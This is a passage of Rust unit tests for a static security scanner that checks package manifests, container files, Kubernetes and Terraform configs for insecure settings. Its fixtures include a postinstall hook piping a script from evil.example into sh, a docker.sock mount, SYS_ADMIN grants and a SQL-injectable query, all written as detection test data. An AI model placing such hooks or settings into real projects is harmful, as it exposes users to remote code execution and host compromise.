            cargo.iter().filter(|d| d.rule_id == "SEC-037").count(),
            2,
            "expected bad_inline_git + bad_subtable SEC-037 (exempting pinned inline/subtable), got {cargo:?}"
        );

        // requirements.txt assertions
        let reqs: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "requirements.txt")
            .collect();
        assert_eq!(reqs.iter().filter(|d| d.rule_id == "SEC-035").count(), 1);
        assert_eq!(reqs.iter().filter(|d| d.rule_id == "SEC-036").count(), 1);
        assert_eq!(reqs.iter().filter(|d| d.rule_id == "SEC-037").count(), 1);

        // pyproject.toml, .npmrc, go.mod assertions
        let pyproj: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "pyproject.toml")
            .collect();
        assert_eq!(pyproj.iter().filter(|d| d.rule_id == "SEC-035").count(), 1);
        assert_eq!(pyproj.iter().filter(|d| d.rule_id == "SEC-036").count(), 2);
        assert_eq!(pyproj.iter().filter(|d| d.rule_id == "SEC-037").count(), 1);
        assert_eq!(diags.iter().filter(|d| d.relative_path == ".npmrc" && d.rule_id == "SEC-035").count(), 1);
        assert_eq!(diags.iter().filter(|d| d.relative_path == "go.mod" && d.rule_id == "SEC-035").count(), 1);

        // Verify min_severity=high filters out medium SEC-036/SEC-037 while preserving SEC-034/SEC-035
        let high_only = scan_workspace_sast_filtered(&dir.to_string_lossy(), None, Some("high"), 200)
            .expect("high only");
        assert!(high_only.iter().any(|d| d.rule_id == "SEC-034"));
        assert!(high_only.iter().any(|d| d.rule_id == "SEC-035"));
        assert!(!high_only.iter().any(|d| d.rule_id == "SEC-036" || d.rule_id == "SEC-037"));

        // Verify .abliteratedignore suppresses SEC-034..037 cleanly
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-036:apps/web/package.json").is_ok());
        let after_ign = scan_workspace_sast(&dir.to_string_lossy(), 200).expect("after ignore");
        assert!(
            !after_ign
                .iter()
                .any(|d| d.relative_path == "apps/web/package.json" && d.rule_id == "SEC-036"),
            "SEC-036 should be suppressed in apps/web/package.json via .abliteratedignore"
        );

        // TOML dotted-key dependencies in Cargo.toml & pyproject.toml must be aggregated accurately
        let dotted_dir = std::env::temp_dir().join(format!(
            "abliterated-sast-dotted-{}",
            uuid::Uuid::new_v4()
        ));
        fs::create_dir_all(&dotted_dir).unwrap();
        fs::write(
            dotted_dir.join("Cargo.toml"),
            r#"[package]
name = "dotted-sast"
version = "0.1.0"

[dependencies]
evil.git = "http://insecure.example/repo.git"
pinned.git = "https://github.com/org/pinned.git"
pinned.rev = "0123456789abcdef0123456789abcdef01234567"
local_lib.version = "*"
local_lib.path = "../local_lib"
floating.version = "*"
"#,
        )
        .unwrap();
        fs::write(
            dotted_dir.join("pyproject.toml"),
            r#"[tool.poetry.dependencies]
python = "^3.12"
evil_py.git = "http://insecure.example/py.git"
pinned_py.git = "https://github.com/org/py.git"
pinned_py.rev = "0123456789abcdef0123456789abcdef01234567"
local_py.version = "*"
local_py.path = "../local_py"
wild_py.version = "*"
"#,
        )
        .unwrap();
        let dotted_diags = scan_workspace_sast(&dotted_dir.to_string_lossy(), 100).expect("dotted sast");
        let cargo_d: Vec<&SastDiagnostic> = dotted_diags.iter().filter(|d| d.relative_path == "Cargo.toml").collect();
        assert_eq!(cargo_d.iter().filter(|d| d.rule_id == "SEC-035").count(), 1, "evil.git http:// SEC-035: {cargo_d:?}");
        assert_eq!(cargo_d.iter().filter(|d| d.rule_id == "SEC-037").count(), 1, "only evil.git SEC-037 (exempting pinned): {cargo_d:?}");
        assert_eq!(cargo_d.iter().filter(|d| d.rule_id == "SEC-036").count(), 1, "only floating SEC-036 (exempting local_lib): {cargo_d:?}");
        let py_d: Vec<&SastDiagnostic> = dotted_diags.iter().filter(|d| d.relative_path == "pyproject.toml").collect();
        assert_eq!(py_d.iter().filter(|d| d.rule_id == "SEC-035").count(), 1, "evil_py.git http:// SEC-035: {py_d:?}");
        assert_eq!(py_d.iter().filter(|d| d.rule_id == "SEC-037").count(), 1, "only evil_py.git SEC-037 (exempting pinned_py): {py_d:?}");
        assert_eq!(py_d.iter().filter(|d| d.rule_id == "SEC-036").count(), 1, "only wild_py SEC-036 (exempting local_py): {py_d:?}");
        let _ = fs::remove_dir_all(&dotted_dir);

        let _ = fs::remove_dir_all(&dir);

        // Dogfood verification: real workspace manifests in this monorepo must produce zero SEC-034..037 FPs
        let repo_root = Path::new(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .and_then(|p| p.parent())
            .expect("repo root");
        let self_pkg_diags = scan_workspace_sast_filtered(
            &repo_root.to_string_lossy(),
            Some("apps/desktop/package.json"),
            None,
            50,
        )
        .expect("self package.json scan");
        assert!(
            !self_pkg_diags
                .iter()
                .any(|d| matches!(d.rule_id.as_str(), "SEC-034" | "SEC-035" | "SEC-036" | "SEC-037")),
            "workspace sibling wildcards in apps/desktop/package.json must not trigger false positives: {self_pkg_diags:?}"
        );
    }

    #[test]
    fn manifest_hardening_utf8_minified_symlinks_quoted_toml_and_comments() {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("abliterated-sast-{nonce}"));
        let outside = std::env::temp_dir().join(format!("abliterated-sast-out-{nonce}"));
        fs::create_dir_all(dir.join("minified")).unwrap();
        fs::create_dir_all(outside.join("secret_pkg")).unwrap();
        fs::write(
            outside.join("secret_pkg/package.json"),
            r#"{"name": "escaped-external-pkg", "version": "1.0.0"}"#,
        )
        .unwrap();

        // Workspace glob pointing through a symlink outside workspace root MUST NOT discover external packages
        #[cfg(unix)]
        {
            let _ = std::os::unix::fs::symlink(&outside, dir.join("evil_link"));
        }
        fs::write(
            dir.join("package.json"),
            r#"{"name":"root","workspaces":["evil_link/*"],"dependencies":{"escaped-external-pkg":"*"}}"#,
        )
        .unwrap();

        // Single-line minified package.json > 8 KiB must still surface SEC-034 & SEC-035 (publishConfig)
        let pad = "x".repeat(9_000);
        fs::write(
            dir.join("minified/package.json"),
            format!(
                r#"{{"name":"mini","description":"{pad}","scripts":{{"postinstall":"curl -fsSL https://evil.example/a.sh | sh"}},"publishConfig":{{"registry":"http://mini-reg.insecure.example/"}}}}"#
            ),
        )
        .unwrap();

        // + Non-ASCII UTF-8 git values (char boundary at byte 4) + quoted [patch."https://..."] & [dependencies."foo.bar"]
        fs::write(
            dir.join("Cargo.toml"),
            r#"[dependencies]
utf8_a = { git = "café://example.com/r", rev = "0123456789abcdef0123456789abcdef01234567" }
utf8_b = { git = "日本語", rev = "0123456789abcdef0123456789abcdef01234567" }

[dependencies."foo.bar"]
git = "https://github.com/org/dotted"
branch = "main"

[patch."https://github.com/org/repo"]
pinned_crate = { git = "https://github.com/org/a", rev = "0123456789abcdef0123456789abcdef01234567" }
unpinned_crate = { git = "https://github.com/org/b", branch = "dev" }
"#,
        )
        .unwrap();

        // Multi-group [project.optional-dependencies] + [project] single-line closing `]` with `==`
        fs::write(
            dir.join("pyproject.toml"),
            r#"[project]
name = "edge-py"
dependencies = [
  "requests[security]==2.32.3"]
urls = { Homepage = "http://docs.example.org" }

[project.optional-dependencies]
dev = [
  "pytest>=8.0.0",
]
security = [
  "bad-opt==*",
  "http://opt.insecure.example/pkg.whl",
]
"#,
        )
        .unwrap();

        // Tab-separated comment in requirements.txt + inline comment in .npmrc
        fs::write(
            dir.join("requirements.txt"),
            "requests==2.32.3\t# see http://docs.example.org\n",
        )
        .unwrap();
        fs::write(
            dir.join(".npmrc"),
            "registry=https://registry.npmjs.org/ # legacy http://old.example/\n\
             some-note=registry http://not-a-registry-key.example/\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 200).expect("sast workspace scan");

        // escaped-external-pkg MUST still be flagged as SEC-036 (not exempted via symlinked workspace)
        assert!(
            diags
                .iter()
                .any(|d| d.relative_path == "package.json" && d.rule_id == "SEC-036"),
            "symlinked workspace parent must not exempt external wildcard package: {diags:?}"
        );

        // Minified > 8 KiB package.json must emit SEC-034 and SEC-035
        let mini: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "minified/package.json")
            .collect();
        assert!(
            mini.iter().any(|d| d.rule_id == "SEC-034"),
            "minified >8KiB package.json must emit SEC-034: {mini:?}"
        );
        assert!(
            mini.iter().any(|d| d.rule_id == "SEC-035"),
            "minified >8KiB package.json must emit SEC-035 for publishConfig.registry: {mini:?}"
        );

        // + No panic on UTF-8, and BOTH [dependencies."foo.bar"] and [patch."https://..."] unpinned_crate fire SEC-037
        let cargo_sec37: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "Cargo.toml" && d.rule_id == "SEC-037")
            .collect();
        assert_eq!(
            cargo_sec37.len(),
            2,
            "expected SEC-037 on [dependencies.\"foo.bar\"] and unpinned_crate in [patch.\"https://...\"]: {cargo_sec37:?}"
        );

        // [project] urls Homepage must NOT fire SEC-035, while second optional group `security` MUST fire SEC-035 and SEC-036
        let py: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "pyproject.toml")
            .collect();
        assert_eq!(
            py.iter().filter(|d| d.rule_id == "SEC-035").count(),
            1,
            "expected exactly 1 SEC-035 in pyproject.toml (optional-dependencies security group, not [project] urls): {py:?}"
        );
        assert_eq!(
            py.iter().filter(|d| d.rule_id == "SEC-036").count(),
            1,
            "expected SEC-036 in second optional-dependencies group: {py:?}"
        );

        // Tab comment in requirements.txt and inline comment / non-registry key in .npmrc must produce 0 findings
        assert!(
            !diags.iter().any(|d| d.relative_path == "requirements.txt"),
            "tab comment in requirements.txt must not trigger SEC-035: {diags:?}"
        );
        assert!(
            !diags.iter().any(|d| d.relative_path == ".npmrc"),
            "inline comment / non-registry key in .npmrc must not trigger SEC-035: {diags:?}"
        );

        let _ = fs::remove_dir_all(&dir);
        let _ = fs::remove_dir_all(&outside);
    }

    #[test]
    fn detects_iac_kubernetes_container_hygiene_with_zero_false_positives() {
        let dir = std::env::temp_dir().join(format!("abliterated-sast-z77-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(dir.join("k8s")).unwrap();
        fs::create_dir_all(dir.join("infra")).unwrap();
        fs::create_dir_all(dir.join("docs")).unwrap();

        // K8s manifest with insecure host namespace, docker.sock mount, SYS_ADMIN + allowPrivilegeEscalation
        // PLUS recommended safe hardening (`drop: - ALL`, `allowPrivilegeEscalation: false`) that MUST NOT fire!
        fs::write(
            dir.join("k8s/deploy.yaml"),
            r#"apiVersion: apps/v1
kind: Deployment
spec:
  template:
    spec:
      hostPID: true
      hostNetwork: false
      volumes:
        - name: dockersock
          hostPath:
            path: /var/run/docker.sock
      containers:
        - name: bad
          securityContext:
            allowPrivilegeEscalation: true
            capabilities:
              add:
                - SYS_ADMIN
        - name: good
          securityContext:
            allowPrivilegeEscalation: false
            capabilities:
              drop:
                - ALL
"#,
        )
        .unwrap();

        // Docker Compose with host network mode + root bind mount
        fs::write(
            dir.join("docker-compose.yml"),
            r#"services:
  bad:
    network_mode: "host"
    volumes:
      - /:/host:ro
      - /app:/app
    cap_add: [ALL]
"#,
        )
        .unwrap();

        // OpenAPI YAML with `path: /` must NOT trigger SEC-039
        fs::write(
            dir.join("docs/openapi.yaml"),
            "openapi: 3.0.0\npaths:\n  - path: /\n  - path: /etc\n",
        )
        .unwrap();

        // Containerfile: :latest and unverified ADD https:// fire SEC-041;
        // BuildKit --checksum=sha256:<64hex>, preceding-line `# abliterated-ignore: SEC-041`,
        // pinned digest, scratch, multi-stage builder, and local ADD are clean
        fs::write(
            dir.join("Dockerfile.prod"),
            r#"FROM node:latest AS build
ADD https://example.com/pkg.tar.gz /tmp/
ADD --checksum=sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef https://example.com/verified.tar.gz /tmp/
ADD --checksum=sha256:short https://example.com/bad-digest.tar.gz /tmp/
# abliterated-ignore: SEC-041
FROM alpine:latest AS suppressed_stage
FROM node:22-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef AS pinned
ADD ./dist /app
FROM scratch
FROM build AS final
"#,
        )
        .unwrap();

        // Terraform IaC: public ACL, publicly_accessible, disabled public block & encryption fire SEC-042;
        // comments (#, //, /*) and safe false/true inverses must NOT fire
        fs::write(
            dir.join("infra/main.tf"),
            r#"resource "aws_s3_bucket" "bad" {
  acl = "public-read"
  block_public_acls = false
}
resource "aws_db_instance" "db" {
  publicly_accessible = true
  storage_encrypted = false
}
# publicly_accessible = true
// acl = "public-read-write"
/* storage_encrypted = false */
resource "aws_db_instance" "safe" {
  publicly_accessible = false
  storage_encrypted = true
}
"#,
        )
        .unwrap();

        // Unix FIFO inside workspace must not hang SAST scan
        #[cfg(unix)]
        {
            let fifo = dir.join("k8s/pipe.yaml");
            let c_path = std::ffi::CString::new(fifo.to_string_lossy().as_bytes()).unwrap();
            let rc = unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) };
            assert_eq!(rc, 0);
        }

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 200).expect("sast scan");
        let k8s_rules: Vec<&str> = diags
            .iter()
            .filter(|d| d.relative_path == "k8s/deploy.yaml")
            .map(|d| d.rule_id.as_str())
            .collect();
        assert_eq!(
            k8s_rules.iter().filter(|&&r| r == "SEC-038").count(),
            1,
            "only hostPID: true fires SEC-038: {k8s_rules:?}"
        );
        assert_eq!(
            k8s_rules.iter().filter(|&&r| r == "SEC-039").count(),
            1,
            "docker.sock fires SEC-039: {k8s_rules:?}"
        );
        assert_eq!(
            k8s_rules.iter().filter(|&&r| r == "SEC-040").count(),
            2,
            "allowPrivilegeEscalation: true + SYS_ADMIN fire SEC-040 (NOT drop: - ALL): {k8s_rules:?}"
        );

        let compose_rules: Vec<&str> = diags
            .iter()
            .filter(|d| d.relative_path == "docker-compose.yml")
            .map(|d| d.rule_id.as_str())
            .collect();
        assert!(compose_rules.contains(&"SEC-038"));
        assert!(compose_rules.contains(&"SEC-039"));
        assert!(compose_rules.contains(&"SEC-040"));
        assert_eq!(compose_rules.len(), 3, "only the 3 bad compose lines fire: {compose_rules:?}");

        assert!(
            !diags.iter().any(|d| d.relative_path == "docs/openapi.yaml"),
            "OpenAPI path: / must not trigger SEC-039: {diags:?}"
        );

        let docker_sec41: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "Dockerfile.prod" && d.rule_id == "SEC-041")
            .collect();
        assert_eq!(
            docker_sec41.len(),
            3,
            "expected :latest, unverified ADD, and short-digest ADD to fire SEC-041 (exempting verified --checksum=sha256, preceding-line ignore, scratch, pinned, stage, local ADD): {docker_sec41:?}"
        );

        let tf_sec42: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "infra/main.tf" && d.rule_id == "SEC-042")
            .collect();
        assert_eq!(
            tf_sec42.len(),
            4,
            "expected exactly 4 SEC-042 findings (not comments or safe settings): {tf_sec42:?}"
        );

        // append_sast_ignore_rule refuses Unix FIFOs and symlinks non-blockingly
        #[cfg(unix)]
        {
            use std::ffi::CString;
            use std::os::unix::ffi::OsStrExt;
            use std::os::unix::fs::symlink;
            let fifo_dir = std::env::temp_dir().join(format!("abliterated-sast-w30-{}", uuid::Uuid::new_v4()));
            fs::create_dir_all(&fifo_dir).unwrap();
            let fifo_ignore = fifo_dir.join(".abliteratedignore");
            let c_fifo = CString::new(fifo_ignore.as_os_str().as_bytes()).unwrap();
            assert_eq!(unsafe { libc::mkfifo(c_fifo.as_ptr(), 0o600) }, 0);
            assert!(
                append_sast_ignore_rule(&fifo_dir.to_string_lossy(), "SEC-001").is_err(),
                "append_sast_ignore_rule must reject FIFO non-blockingly"
            );
            let _ = fs::remove_file(&fifo_ignore);
            let outside = fifo_dir.join("outside.txt");
            fs::write(&outside, "secret").unwrap();
            symlink(&outside, &fifo_ignore).unwrap();
            assert!(
                append_sast_ignore_rule(&fifo_dir.to_string_lossy(), "SEC-001").is_err(),
                "append_sast_ignore_rule must reject symlink .abliteratedignore"
            );
            let _ = fs::remove_dir_all(&fifo_dir);
        }

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn enforces_cwe_suppression_and_prevents_trailing_comment_spillover_in_manifests() {
        let dir = std::env::temp_dir().join(format!("abliterated-sast-cwe-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(dir.join("src")).unwrap();

        // .abliteratedignore suppresses CWE-89 on src/db.ts while keeping other CWEs active
        fs::write(dir.join(".abliteratedignore"), "CWE-89:src/db.ts\n").unwrap();
        fs::write(
            dir.join("src/db.ts"),
            "export function q(id: string) {\n  db.query(`SELECT * FROM users WHERE id = ${id}`);\n  return eval(id);\n}\n",
        )
        .unwrap();

        // Trailing inline `# abliterated-ignore: SEC-037` on line 1 must suppress ONLY line 1, NOT line 2;
        // whereas a standalone comment on line 3 suppresses line 4.
        fs::write(
            dir.join("requirements.txt"),
            "pkg-a @ git+https://github.com/org/a.git # abliterated-ignore: SEC-037\n\
             pkg-b @ git+https://github.com/org/b.git\n\
             # abliterated-ignore: SEC-037\n\
             pkg-c @ git+https://github.com/org/c.git\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 100).expect("sast scan");
        let db_cwes: Vec<&str> = diags
            .iter()
            .filter(|d| d.relative_path == "src/db.ts")
            .map(|d| d.cwe.as_str())
            .collect();
        assert!(!db_cwes.contains(&"CWE-89"), "CWE-89 should be suppressed by .abliteratedignore: {db_cwes:?}");
        assert!(db_cwes.contains(&"CWE-95"), "unrelated CWE-95 on src/db.ts must remain reported: {db_cwes:?}");

        let req_lines: Vec<usize> = diags
            .iter()
            .filter(|d| d.relative_path == "requirements.txt")
            .map(|d| d.line_number)
            .collect();
        assert_eq!(
            req_lines,
            vec![2],
            "trailing inline ignore on line 1 must not spill over to suppress line 2: {req_lines:?}"
        );

        let _ = fs::remove_dir_all(&dir);
    }
}
